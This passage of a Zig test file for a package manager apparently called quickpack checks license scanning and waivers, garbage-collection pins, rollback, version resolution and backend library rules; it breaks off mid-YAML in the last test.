test "license-gate (#273): fault-injecting reader fails at open, first chunk, and middle chunk -> refused" {
    const alloc = std.testing.allocator;

    const FaultReader = struct {
        data: []const u8,
        offset: usize = 0,
        chunk_size: usize = 32,
        fail_on_call: usize,
        calls: usize = 0,

        pub fn read(self: *@This(), dst: []u8) error{Io}!usize {
            self.calls += 1;
            if (self.calls == self.fail_on_call) return error.Io;
            if (self.offset >= self.data.len) return 0;
            const n = @min(@min(dst.len, self.chunk_size), self.data.len - self.offset);
            @memcpy(dst[0..n], self.data[self.offset .. self.offset + n]);
            self.offset += n;
            return n;
        }
    };

    const scan_buf = try alloc.alloc(u8, 64 + license.STREAM_TAIL_RESERVE);
    defer alloc.free(scan_buf);

    // 1. Fail on open (non-existent file in coverEntry -> .refused)
    {
        var rep = license.LicenseReport.init(alloc);
        defer rep.deinit();
        var ctx: license.CoverContext = .{
            .allocator = alloc,
            .root_display = "pkg",
            .package_name = "pkg",
            .is_dependency = false,
            .report = &rep,
            .scan_buf = scan_buf,
        };
        const out = try license.coverEntry(&ctx, .{
            .parent_fd = fsopen.CWD,
            .name = "definitely-missing-license-gate-file-xyz",
            .rel_path = "definitely-missing-license-gate-file-xyz",
            .kind = .file,
            .depth = 0,
        }, null);
        try std.testing.expectEqual(license.Outcome.refused, out);
        try std.testing.expectEqual(@as(usize, 1), rep.refused.items.len);
    }

    // 2. Fail on first chunk (call 1)
    {
        var rep = license.LicenseReport.init(alloc);
        defer rep.deinit();
        var ctx: license.CoverContext = .{
            .allocator = alloc,
            .root_display = "pkg",
            .package_name = "pkg",
            .is_dependency = false,
            .report = &rep,
            .scan_buf = scan_buf,
        };
        var r: FaultReader = .{
            .data = "// " ++ license.MARKER_ASCII ++ " MIT\n// " ++ license.MARKER_ASCII ++ " MIT\n" ++
                "// " ++ license.MARKER_ASCII ++ " MIT\n// " ++ license.MARKER_ASCII ++ " MIT\n",
            .fail_on_call = 1,
        };
        const out = try license.coverRegularFileWithReader(&ctx, .{
            .parent_fd = fsopen.CWD,
            .name = "a.c",
            .rel_path = "a.c",
            .kind = .file,
            .depth = 0,
        }, null, &r);
        try std.testing.expectEqual(license.Outcome.refused, out);
        try std.testing.expectEqual(@as(usize, 1), rep.refused.items.len);
    }

    // 3. Fail on a post-slide read (strictly after fill #1 + slide #1 complete, payload > scan_buf)
    {
        var rep = license.LicenseReport.init(alloc);
        defer rep.deinit();
        var ctx: license.CoverContext = .{
            .allocator = alloc,
            .root_display = "pkg",
            .package_name = "pkg",
            .is_dependency = false,
            .report = &rep,
            .scan_buf = scan_buf,
        };
        const big = try alloc.alloc(u8, scan_buf.len + 1024);
        defer alloc.free(big);
        @memset(big, 'a');
        // Fill #1 consumes ceil(scan_buf.len / 64) calls; the next call runs AFTER the first window slide.
        const first_post_slide_call = (scan_buf.len + 63) / 64 + 1;
        var r: FaultReader = .{ .data = big, .chunk_size = 64, .fail_on_call = first_post_slide_call };
        const out = try license.coverRegularFileWithReader(&ctx, .{
            .parent_fd = fsopen.CWD,
            .name = "b.c",
            .rel_path = "b.c",
            .kind = .file,
            .depth = 0,
        }, null, &r);
        try std.testing.expect(r.offset >= scan_buf.len);
        try std.testing.expectEqual(license.Outcome.refused, out);
        try std.testing.expectEqual(@as(usize, 1), rep.refused.items.len);
    }
}

test "license-gate (#273): single-pass ASCII, UTF-16LE, UTF-16BE chunk-boundary overlap and 4 KiB line limit" {
    const alloc = std.testing.allocator;

    const SmallChunkReader = struct {
        data: []const u8,
        offset: usize = 0,
        step: usize = 17,

        pub fn read(self: *@This(), dst: []u8) error{}!usize {
            if (self.offset >= self.data.len) return 0;
            const n = @min(@min(dst.len, self.step), self.data.len - self.offset);
            @memcpy(dst[0..n], self.data[self.offset .. self.offset + n]);
            self.offset += n;
            return n;
        }
    };

    // Build a payload LARGER than `scan_buf` (`64 + STREAM_TAIL_RESERVE`) so real window
    // slides occur with `eof == false`.
    // Fill #1 reads `scan_buf_len` bytes -> `safe_end = 64`.
    // Placing UTF-16BE's leading 0x00 at offset 63 (`safe_end - 1`) and 'S' at offset 64 (`safe_end`)
    // directly exercises `keep_from = safe_end - 1` (mutating to `safe_end` drops 0x00 and fails).
    var payload: std.ArrayListUnmanaged(u8) = .empty;
    defer payload.deinit(alloc);

    const scan_buf_len = 64 + license.STREAM_TAIL_RESERVE;
    const scan_buf = try alloc.alloc(u8, scan_buf_len);
    defer alloc.free(scan_buf);

    // 1. UTF-16BE marker whose leading 0x00 sits at offset 63 (`safe_end - 1`) and 'S' at 64 (`safe_end`).
    try payload.appendNTimes(alloc, 'Z', 63);
    const u16be_line = license.MARKER_ASCII ++ " AGPL-3.0-only\n";
    for (u16be_line) |ch| {
        try payload.append(alloc, 0);
        try payload.append(alloc, ch);
    }

    // 2. ASCII marker straddling a later slide boundary (offset 190..228, crossing slide at 64 + 2*63 = 190).
    try payload.appendNTimes(alloc, 'X', 49);
    try payload.appendSlice(alloc, license.MARKER_ASCII ++ " GPL-3.0-only\n");

    // 3. UTF-16LE marker straddling another slide boundary.
    try payload.appendNTimes(alloc, 'Y', 41);
    const u16le_line = license.MARKER_ASCII ++ " LGPL-3.0-only\n";
    for (u16le_line) |ch| {
        try payload.append(alloc, ch);
        try payload.append(alloc, 0);
    }

    // 4. Pad beyond `scan_buf_len + 512` so earlier windows run with `eof == false` and slide repeatedly.
    try payload.appendNTimes(alloc, 'P', scan_buf_len + 512);

    var spdx_out: std.ArrayListUnmanaged([]u8) = .empty;
    defer {
        for (spdx_out.items) |s| alloc.free(s);
        spdx_out.deinit(alloc);
    }
    var r: SmallChunkReader = .{ .data = payload.items, .step = 13 };
    try license.scanStream(alloc, &r, scan_buf, null, null, 0, &spdx_out);

    try std.testing.expectEqual(@as(usize, 3), spdx_out.items.len);
    try std.testing.expectEqualStrings("AGPL-3.0-only", spdx_out.items[0]);
    try std.testing.expectEqualStrings("GPL-3.0-only", spdx_out.items[1]);
    try std.testing.expectEqualStrings("LGPL-3.0-only", spdx_out.items[2]);

    // 5. Empty SPDX values (ASCII, UTF-16LE, UTF-16BE) MUST record "UNKNOWN" (fail-closed, N5).
    {
        var empty_payload: std.ArrayListUnmanaged(u8) = .empty;
        defer empty_payload.deinit(alloc);
        try empty_payload.appendSlice(alloc, "// " ++ license.MARKER_ASCII ++ "\n");
        for (license.MARKER_ASCII ++ "\r\n") |ch| {
            try empty_payload.append(alloc, ch);
            try empty_payload.append(alloc, 0);
        }
        for (license.MARKER_ASCII ++ "\n") |ch| {
            try empty_payload.append(alloc, 0);
            try empty_payload.append(alloc, ch);
        }
        var spdx_empty: std.ArrayListUnmanaged([]u8) = .empty;
        defer {
            for (spdx_empty.items) |s| alloc.free(s);
            spdx_empty.deinit(alloc);
        }
        var r_empty: SmallChunkReader = .{ .data = empty_payload.items, .step = 19 };
        try license.scanStream(alloc, &r_empty, scan_buf, null, null, 0, &spdx_empty);
        try std.testing.expectEqual(@as(usize, 3), spdx_empty.items.len);
        for (spdx_empty.items) |s| {
            try std.testing.expectEqualStrings("UNKNOWN", s);
        }
    }

    // 6. Identifier line > 4096 bytes without newline MUST fail with SpdxLineTooLong!
    var overlong: std.ArrayListUnmanaged(u8) = .empty;
    defer overlong.deinit(alloc);
    try overlong.appendSlice(alloc, license.MARKER_ASCII ++ " ");
    try overlong.appendNTimes(alloc, 'A', license.MAX_SPDX_LINE_BYTES + 64);
    try overlong.append(alloc, '\n');

    var spdx_over: std.ArrayListUnmanaged([]u8) = .empty;
    defer {
        for (spdx_over.items) |s| alloc.free(s);
        spdx_over.deinit(alloc);
    }
    var r_over: SmallChunkReader = .{ .data = overlong.items, .step = 31 };
    try std.testing.expectError(
        error.SpdxLineTooLong,
        license.scanStream(alloc, &r_over, scan_buf, null, null, 0, &spdx_over),
    );
}

test "license-gate (#273): declaredLicense reads root only and fails on unreadable root file" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // Root MIT LICENSE + nested GPL COPYING -> declaredLicense returns MIT only (root-only, never blocks).
    try tmp.dir.createDirPath(io, "pkg/third_party");
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg/third_party/COPYING",
        .data = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });

    const pkg_path = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_path);
    var decl = try license.declaredLicenseAt(alloc, pkg_path);
    defer decl.deinit();
    try std.testing.expectEqualStrings("MIT", decl.primary.?);
    try std.testing.expectEqual(@as(usize, 1), decl.findings.items.len);

    // Unreadable (chmod 000) root LICENSE returns error.UnreadableRootLicense (never "none").
    if (std.c.geteuid() != 0) {
        const lic_z = try std.fmt.allocPrintSentinel(alloc, "{s}/pkg/LICENSE", .{root}, 0);
        defer alloc.free(lic_z);
        try std.testing.expectEqual(@as(c_int, 0), std.c.chmod(lic_z.ptr, 0));
        defer _ = std.c.chmod(lic_z.ptr, 0o644);
        try std.testing.expectError(error.UnreadableRootLicense, license.declaredLicenseAt(alloc, pkg_path));
    }

    // Waivers round-trip in LicensePolicy YAML and reject malformed entries.
    const valid_sha = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    var m = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: demo
        \\  version: 0.1.0
        \\licenses:
        \\  waive:
        \\    - package: demo
        \\      path: fixtures/gpl.c
        \\      sha256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
        \\      reason: test fixture
        \\
    );
    defer m.deinit();
    try std.testing.expectEqual(@as(usize, 1), m.license_policy.?.waive.items.len);
    try std.testing.expect(m.license_policy.?.findMatchingWaiver("demo", "fixtures/gpl.c", valid_sha) != null);
    const dumped = try m.serialize(alloc);
    defer alloc.free(dumped);
    var m2 = try manifest.Manifest.parseFromYaml(alloc, dumped);
    defer m2.deinit();
    try std.testing.expectEqual(@as(usize, 1), m2.license_policy.?.waive.items.len);
    try std.testing.expectEqualStrings("fixtures/gpl.c", m2.license_policy.?.waive.items[0].path);

    // Reject bad sha256 or path traversal in waive.
    try std.testing.expectError(error.InvalidLicensePolicy, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: demo
        \\licenses:
        \\  waive:
        \\    - package: demo
        \\      path: ../escape.c
        \\      sha256: 0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
        \\      reason: bad
        \\
    ));
    try std.testing.expectError(error.InvalidLicensePolicy, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: demo
        \\licenses:
        \\  waive:
        \\    - package: demo
        \\      path: ok.c
        \\      sha256: not-64-hex
        \\      reason: bad
        \\
    ));
}

test "#466 (P13): gc pin marker is <slot>/.pin outside hashed store and survives rollback" {
    const gc = @import("history.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    try tmp.dir.createDirPath(io, "upstream");
    try tmp.dir.writeFile(io, .{
        .sub_path = "upstream/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "upstream/data", .data = "one" });

    const orig_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(orig_cwd);
    const root_z = try alloc.dupeSentinel(u8, root, 0);
    defer alloc.free(root_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(orig_cwd.ptr);

    const yaml =
        \\package:
        \\  name: pin-demo
        \\  version: 0.1.0
        \\libs:
        \\  fixture:
        \\    source: path
        \\    path: upstream
        \\
    ;
    var m = try manifest.Manifest.parseFromYaml(alloc, yaml);
    defer m.deinit();
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();

    // Two installs produce a rollback history slot holding generation "one".
    const test_triple: manifest.TargetTriple = .{ .backend = "cpu", .os = "macos", .arch = "arm64" };
    _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .target_triple = test_triple });
    try std.Io.Dir.cwd().writeFile(io, .{ .sub_path = "upstream/data", .data = "two" });
    _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{ .target_triple = test_triple });

    const cwd = std.Io.Dir.cwd();
    const prev_id = try cwd.readFileAlloc(io, ".quickpack/.qpk-previous", alloc, .limited(128));
    defer alloc.free(prev_id);

    // 1. An orphan slot with store/.pin MUST NOT be protected by gc.
    try cwd.createDirPath(io, ".qpk-history/qpk-STOREP/store");
    const live_lock = try cwd.readFileAlloc(io, ".quickpack/.qpk-lock", alloc, .limited(4 * 1024 * 1024));
    defer alloc.free(live_lock);
    try cwd.writeFile(io, .{ .sub_path = ".qpk-history/qpk-STOREP/store/.qpk-lock", .data = live_lock });
    try cwd.writeFile(io, .{ .sub_path = ".qpk-history/qpk-STOREP/store/.pin", .data = "" });

    // 2. An orphan slot with <slot>/.pin MUST be protected by gc.
    try cwd.createDirPath(io, ".qpk-history/qpk-SLOTPN/store");
    try cwd.writeFile(io, .{ .sub_path = ".qpk-history/qpk-SLOTPN/store/.qpk-lock", .data = live_lock });
    try cwd.writeFile(io, .{ .sub_path = ".qpk-history/qpk-SLOTPN/.pin", .data = "" });

    const rep1 = try gc.collect(alloc, io, false, .{}, null);
    try std.testing.expectEqual(@as(usize, 1), rep1.removed);
    try std.testing.expectError(error.FileNotFound, cwd.statFile(io, ".qpk-history/qpk-STOREP", .{}));
    _ = try cwd.statFile(io, ".qpk-history/qpk-SLOTPN", .{});

    // 3. Pinning <prev_slot>/.pin (outside store/) lets rollback succeed without HashMismatch,
    //    and after rollback swaps the slot's store, <prev_slot>/.pin protects the displaced generation.
    const prev_pin = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/.pin", .{prev_id});
    defer alloc.free(prev_pin);
    try cwd.writeFile(io, .{ .sub_path = prev_pin, .data = "" });

    try fetcher.rollback(alloc, io, .{}, null);
    const rolled_data = try cwd.readFileAlloc(io, ".quickpack/libs/fixture/data", alloc, .limited(64));
    defer alloc.free(rolled_data);
    try std.testing.expectEqualStrings("one", rolled_data);

    const rep2 = try gc.collect(alloc, io, false, .{}, null);
    try std.testing.expectEqual(@as(usize, 0), rep2.removed);
    const displaced_data_path = try std.fmt.allocPrint(alloc, ".qpk-history/{s}/store/libs/fixture/data", .{prev_id});
    defer alloc.free(displaced_data_path);
    const displaced_data = try cwd.readFileAlloc(io, displaced_data_path, alloc, .limited(64));
    defer alloc.free(displaced_data);
    try std.testing.expectEqualStrings("two", displaced_data);

    // Removing <prev_slot>/.pin allows gc to collect the displaced slot.
    try cwd.deleteFile(io, prev_pin);
    const rep3 = try gc.collect(alloc, io, false, .{}, null);
    try std.testing.expectEqual(@as(usize, 1), rep3.removed);
}

test "#466 F-P26: missing Manifest.version is null and consumer SemVer range against versionless path dep is refused" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    // 1. P26 probe: Manifest without version parses with version == null and omits version on serialize.
    {
        var parsed = try manifest.Manifest.parseFromYaml(alloc, "package:\n  name: x\n");
        defer parsed.deinit();
        try std.testing.expect(parsed.version == null);
        const ser = try parsed.serialize(alloc);
        defer alloc.free(ser);
        try std.testing.expect(std.mem.indexOf(u8, ser, "version:") == null);

        var def_m = try manifest.Manifest.initDefault(alloc, "x");
        defer def_m.deinit();
        try std.testing.expect(def_m.version == null);

        // Notices for a versionless project omit "@0.1.0".
        const notices_empty = try license.generateNoticesEmpty(alloc, "x", null);
        defer alloc.free(notices_empty);
        try std.testing.expect(std.mem.indexOf(u8, notices_empty, "**x**") != null);
        try std.testing.expect(std.mem.indexOf(u8, notices_empty, "0.1.0") == null);
    }

    // 2. Consumer SemVer range ^0.1.0 against a versionless path dep is refused.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(cwd);
    const orig_cwd = try alloc.dupeSentinel(u8, cwd, 0);
    defer alloc.free(orig_cwd);
    const root_z = try std.fmt.allocPrintSentinel(alloc, "{s}/.zig-cache/tmp/{s}", .{ cwd, &tmp.sub_path }, 0);
    defer alloc.free(root_z);

    try tmp.dir.createDirPath(io, "upstream");
    try tmp.dir.writeFile(io, .{
        .sub_path = "upstream/quickpack.yaml",
        .data = "package:\n  name: versionless_pkg\n  license: MIT\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "upstream/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    const root_yaml =
        \\package:
        \\  name: consumer_app
        \\libs:
        \\  versionless_pkg:
        \\    source: path
        \\    path: upstream
        \\    version: "^0.1.0"
        \\
    ;
    try tmp.dir.writeFile(io, .{ .sub_path = "quickpack.yaml", .data = root_yaml });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(orig_cwd.ptr);

    var m = try manifest.Manifest.parseFromYaml(alloc, root_yaml);
    defer m.deinit();
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    try std.testing.expectError(
        fetcher.FetchError.VersionResolutionFailed,
        fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "cpu", .{
            .target_triple = .{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        }),
    );
}

test "#466 P20: LockEntry.displayVersionAlloc routes through installedManifest and does not fall back on symlinked adapted manifest" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    try tmp.dir.createDirPath(io, ".quickpack/libs/dual_ver");
    try tmp.dir.writeFile(io, .{
        .sub_path = ".quickpack/libs/dual_ver/quickpack.yaml",
        .data = "package:\n  name: dual_ver\n  version: 1.0.0\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = ".quickpack/libs/dual_ver/.quickpack-adapted.yaml",
        .data = "package:\n  name: dual_ver\n  version: 2.0.0\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "outside.yaml",
        .data = "package:\n  name: dual_ver\n  version: 3.0.0\n",
    });

    const store_root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/.quickpack", .{&tmp.sub_path});
    defer alloc.free(store_root);
    var opened_st = try store_mod.Store.openRoot(alloc, store_root);
    defer opened_st.deinit(alloc);
    const st = &opened_st.ok;

    var entry: manifest.LockEntry = .{
        .name = try alloc.dupe(u8, "dual_ver"),
        .kind = .lib,
        .source = .path,
        .resolved = try alloc.dupe(u8, "path:upstream"),
        .sha256 = try alloc.dupe(u8, "sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
        .adapter = try alloc.dupe(u8, "overlay"),
    };
    defer entry.deinit(alloc);

    // 1. Regular `.quickpack-adapted.yaml` wins over `quickpack.yaml` when lock has `adapter: overlay`.
    {
        const v = (try entry.displayVersionAlloc(alloc, st)).?;
        defer alloc.free(v);
        try std.testing.expectEqualStrings("2.0.0", v);
    }

    // 2. Symlinked `.quickpack-adapted.yaml` must NOT silently fall back to `quickpack.yaml` ("1.0.0").
    try tmp.dir.deleteFile(io, ".quickpack/libs/dual_ver/.quickpack-adapted.yaml");
    try tmp.dir.symLink(io, "../../../outside.yaml", ".quickpack/libs/dual_ver/.quickpack-adapted.yaml", .{});
    const sym_v = try entry.displayVersionAlloc(alloc, st);
    if (sym_v) |v| alloc.free(v);
    try std.testing.expect(sym_v == null);
}

test "#2090: LockEntry.displayVersionAlloc reads the tag prefix of the release that a package from a subfolder pins" {
    const alloc = std.testing.allocator;

    var entry: manifest.LockEntry = .{
        .name = try alloc.dupe(u8, "quickserve"),
        .kind = .lib,
        .source = .github,
        .resolved = try alloc.dupe(u8, "git+https://github.com/quicksilver-ai/quicksilver.git"),
        .subdir = try alloc.dupe(u8, "packages/quickserve"),
        .commit = try alloc.dupe(u8, "48efb88bc6c2abcdef0123456789abcdef012345"),
        .tag = try alloc.dupe(u8, "qsrv-v0.1.4"),
        .archive_sha256 = try alloc.dupe(u8, "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"),
        .sha256 = try alloc.dupe(u8, "sha256-tree-v2:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),
    };
    defer entry.deinit(alloc);
    try entry.edges.append(alloc, .{
        .from = try alloc.dupe(u8, "root:global"),
        .want = try alloc.dupe(u8, "^0.1.4"),
        .tag = try alloc.dupe(u8, "qsrv-v0.1.4"),
    });

    const pinned = try entry.displayVersionAlloc(alloc, null);
    defer if (pinned) |v| alloc.free(v);
    try std.testing.expectEqualStrings("0.1.4", pinned orelse "null");

    // Without a release pin the lock does not say which prefix names the package.
    alloc.free(entry.archive_sha256.?);
    entry.archive_sha256 = null;
    const unpinned = try entry.displayVersionAlloc(alloc, null);
    if (unpinned) |v| alloc.free(v);
    try std.testing.expect(unpinned == null);
}

test "#466 F-P21: backend library names share one rule; unloadable refused, helpers still wired" {
    const backend_catalog = @import("backend_catalog");
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const suffix = if (@import("builtin").os.tag == .macos) ".dylib" else ".so";
    const host_os = if (@import("builtin").os.tag == .macos) "macos" else "linux";

    // Single shared rule check (owned by `backend_catalog`, delegated by `packages/quicksilver-core/backend/registry.zig`).
    try std.testing.expect(!backend_catalog.isBackendLibFilename("libmybackend.dylib", ".dylib"));
    try std.testing.expect(!backend_catalog.isBackendLibFilename("libmybackend.so", ".so"));
    try std.testing.expect(!backend_catalog.isBackendLibFilename("libquickrdna.dylib", ".dylib"));
    try std.testing.expect(!backend_catalog.isBackendLibFilename("libquickmetal.so", ".dylib"));
    try std.testing.expect(!backend_catalog.isBackendLibFilename("sub/libquickmetal.dylib", ".dylib"));
    try std.testing.expect(backend_catalog.isBackendLibFilename("libquickmetal.dylib", ".dylib"));
    try std.testing.expect(backend_catalog.isBackendLibFilename("libquickcuda.so", ".so"));
    try std.testing.expectEqual(@as(?backend_catalog.Kind, .cuda), backend_catalog.kindOfLibName("/opt/lib/libquickcuda.so.1.2"));
    try std.testing.expectEqual(@as(?backend_catalog.Kind, null), backend_catalog.kindOfLibName("libquickcuda.so.1.bad"));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(cwd);
    const orig_cwd = try alloc.dupeSentinel(u8, cwd, 0);
    defer alloc.free(orig_cwd);
    const root_z = try std.fmt.allocPrintSentinel(alloc, "{s}/.zig-cache/tmp/{s}", .{ cwd, &tmp.sub_path }, 0);
    defer alloc.free(root_z);

    // Case 1: backend package with unloadable entrypoint `libmybackend` -> refused.
    try tmp.dir.createDirPath(io, "bad_ep/lib");
    try tmp.dir.writeFile(io, .{
        .sub_path = "bad_ep/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "bad_ep/lib/libmybackend" ++ suffix,
        .data = "NOT_LOADABLE\n",
    });

    // Case 2: backend package without entrypoint whose only library is `libmybackend` -> refused.
    try tmp.dir.createDirPath(io, "bad_noep/lib");
    try tmp.dir.writeFile(io, .{
        .sub_path = "bad_noep/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "bad_noep/lib/libmybackend" ++ suffix,
        .data = "NOT_LOADABLE\n",
    });

    // Case 3: backend package with recognized `libquickmetal` + helper `libhelper` -> accepted & both wired.
    try tmp.dir.createDirPath(io, "good_be/lib");
    try tmp.dir.writeFile(io, .{
        .sub_path = "good_be/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "good_be/lib/libquickmetal" ++ suffix,
        .data = "LOADABLE_BACKEND\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "good_be/lib/libhelper" ++ suffix,
        .data = "HELPER_PAYLOAD\n",
    });

    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(root_z.ptr));
    defer _ = std.c.chdir(orig_cwd.ptr);

    const triple = manifest.TargetTriple{ .backend = "metal", .os = host_os, .arch = "arm64" };

    // Case 1 fails with UnsupportedBackendLibrary.
    {
        const y = try std.fmt.allocPrint(alloc,
            \\package:
            \\  name: app1
            \\  version: 0.1.0
            \\backends:
            \\  mybe:
            \\    source: path
            \\    path: bad_ep
            \\    entrypoints:
            \\      default:
            \\        library: lib/libmybackend{s}
            \\
        , .{suffix});
        defer alloc.free(y);
        var m = try manifest.Manifest.parseFromYaml(alloc, y);
        defer m.deinit();
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        try std.testing.expectError(
            fetcher.FetchError.UnsupportedBackendLibrary,
            fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "metal", .{ .target_triple = triple }),
        );
    }

    // Case 2 fails with UnsupportedBackendLibrary.
    {
        const y =
            \\package:
            \\  name: app2
            \\  version: 0.1.0
            \\backends:
            \\  mybe_noep:
            \\    source: path
            \\    path: bad_noep
            \\
        ;
        var m = try manifest.Manifest.parseFromYaml(alloc, y);
        defer m.deinit();
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        try std.testing.expectError(
            fetcher.FetchError.UnsupportedBackendLibrary,
            fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "metal", .{ .target_triple = triple }),
        );
    }

    // Case 3 succeeds (including `{ext}` expansion) and wires BOTH libquickmetal and helper libhelper.
    {
        const y =
            \\package:
            \\  name: app3
            \\  version: 0.1.0
            \\backends:
            \\  goodbe:
            \\    source: path
            \\    path: good_be
            \\    entrypoints:
            \\      default:
            \\        library: lib/libquickmetal{ext}
            \\
        ;
        var m = try manifest.Manifest.parseFromYaml(alloc, y);
        defer m.deinit();
        var lf = manifest.Lockfile.init(alloc);
        defer lf.deinit();
        _ = try fetcher.installTransactional(alloc, io, &m, &lf, &.{}, "metal", .{ .target_triple = triple });

        const wired_main = try std.Io.Dir.cwd().readFileAlloc(io, ".quickpack/backends/libquickmetal" ++ suffix, alloc, .limited(1024));
        defer alloc.free(wired_main);
        try std.testing.expectEqualStrings("LOADABLE_BACKEND\n", wired_main);

        const wired_helper = try std.Io.Dir.cwd().readFileAlloc(io, ".quickpack/backends/libhelper" ++ suffix, alloc, .limited(1024));
        defer alloc.free(wired_helper);
        try std.testing.expectEqualStrings("HELPER_PAYLOAD\n", wired_helper);
    }
}

test "#466 P19: root license_policy change invalidates retained roots on filtered install and remove" {
    const resolution = @import("resolution.zig");
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const host_os = if (@import("builtin").os.tag == .macos) "macos" else "linux";
    const triple = manifest.TargetTriple{ .backend = "cpu", .os = host_os, .arch = "arm64" };
    const sec_key = if (@import("builtin").os.tag == .macos) "cpu/macos/arm64" else "cpu/linux/arm64";

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(cwd);
    const orig_cwd = try alloc.dupeSentinel(u8, cwd, 0);
    defer alloc.free(orig_cwd);
    const root_z = try std.fmt.allocPrintSentinel(alloc, "{s}/.zig-cache/tmp/{s}", .{ cwd, &tmp.sub_path }, 0);
    defer alloc.free(root_z);

    // Three local path dependencies: one GPL-3.0-only (copyleft) and two MIT.
    try tmp.dir.createDirPath(io, "pkg_gpl");
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg_gpl/quickpack.yaml",
        .data = "package:\n  name: pkg_gpl\n  version: 1.0.0\n  license: GPL-3.0-only\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg_gpl/LICENSE",
        .data = "GNU GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n",
    });

    try tmp.dir.createDirPath(io, "pkg_mit");
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg_mit/quickpack.yaml",
        .data = "package:\n  name: pkg_mit\n  version: 1.0.0\n  license: MIT\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg_mit/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });

    try tmp.dir.createDirPath(io, "pkg_extra");
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg_extra/quickpack.yaml",
        .data = "package:\n  name: pkg_extra\n  version: 1.0.0\n  license: MIT\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg_extra/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });

    const yaml_allow_3 =
        \\package:
        \\  name: p19_app
        \\  version: 0.1.0
        \\licenses:
        \\  allow_copyleft: true
        \\libs:
        \\  pkg_gpl:
        \\    source: path
        \\    path: pkg_gpl
        \\  pkg_mit:
        \\    source: path
        \\    path: pkg_mit
        \\  pkg_extra:
        \\    source: path
        \\    path: pkg_extra
        \\
    ;
    const yaml_strict_3 =
        \\package:
        \\  name: p19_app
        \\  version: 0.1.0
        \\licenses:
        \\  allow_copyleft: false
        \\libs:
        \\  pkg_gpl:
        \\    source: path
        \\    path: pkg_gpl
        \\  pkg_mit:
        \\    source: path
        \\    path: pkg_mit
        \\  pkg_extra:
